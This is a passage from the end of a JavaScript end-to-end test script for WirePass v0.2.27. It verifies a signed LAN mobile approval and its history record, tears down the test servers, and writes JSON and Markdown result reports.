          device_id: pairedDev.device_id,
          signature_b64: decSig,
          payload: {
            request_id: lanItem.request_id,
            version: lanItem.version,
            challenge_nonce: lanItem.challenge_nonce,
            decision: 'approve_once'
          }
        })
      });
      assert.equal(lanDecideResp.status, 200);

      const proxy2Resp = await pendingProxy2;
      assert.equal(proxy2Resp.status, 200);

      const histResp = await fetch(`${qUrl}/v1/approvals/history`, {
        headers: { Authorization: `Bearer ${adminTok}` }
      });
      const hist = await histResp.json();
      assert.ok(
        hist.some((h) => h.approver_device === 'Pixel 8 E2E' && h.outcome === 'approved_once'),
        'approval history must attribute LAN mobile approver device'
      );

      await fetch(`${qUrl}/v1/lan-approver/disable`, {
        method: 'POST',
        headers: { Authorization: `Bearer ${adminTok}` }
      });

      return {
        asyncApprovalQueueVerified: true,
        sdkGatewayVerified: true,
        lanMobileEd25519ApproverVerified: true
      };
    } finally {
      qDaemon.kill('SIGTERM');
      gwApiServer.closeAllConnections?.();
      gwApiServer.close();
    }
  });
} finally {
  if (targetApiServer) {
    targetApiServer.closeAllConnections?.();
    targetApiServer.close();
  }
  if (daemonProc) {
    daemonProc.kill('SIGTERM');
  }
  fs.rmSync(tmpDir, { recursive: true, force: true });
}

fs.mkdirSync(RESULTS_DIR, { recursive: true });
const report = {
  timestamp: new Date().toISOString(),
  platform: process.platform,
  arch: process.arch,
  total: scenarios.length,
  passed: scenarios.filter((s) => s.status === 'passed').length,
  failed: scenarios.filter((s) => s.status === 'failed').length,
  scenarios
};

fs.writeFileSync(path.join(RESULTS_DIR, 'e2e-report.json'), JSON.stringify(report, null, 2));

const mdLines = [
  '# WirePass v0.2.27 E2E Verification Report',
  '',
  `- Timestamp: ${report.timestamp}`,
  `- Platform: ${report.platform}/${report.arch}`,
  `- Summary: **${report.passed}/${report.total} passed**`,
  '',
  '| Scenario | Status | Duration (ms) |',
  '| --- | --- | ---: |',
  ...scenarios.map((s) => `| ${s.name} | ${s.status.toUpperCase()} | ${s.durationMs} |`),
  ''
];
fs.writeFileSync(path.join(RESULTS_DIR, 'e2e-report.md'), mdLines.join('\n'));
process.stdout.write(`E2E REPORT WRITTEN TO ${path.join(RESULTS_DIR, 'e2e-report.json')}\n`);
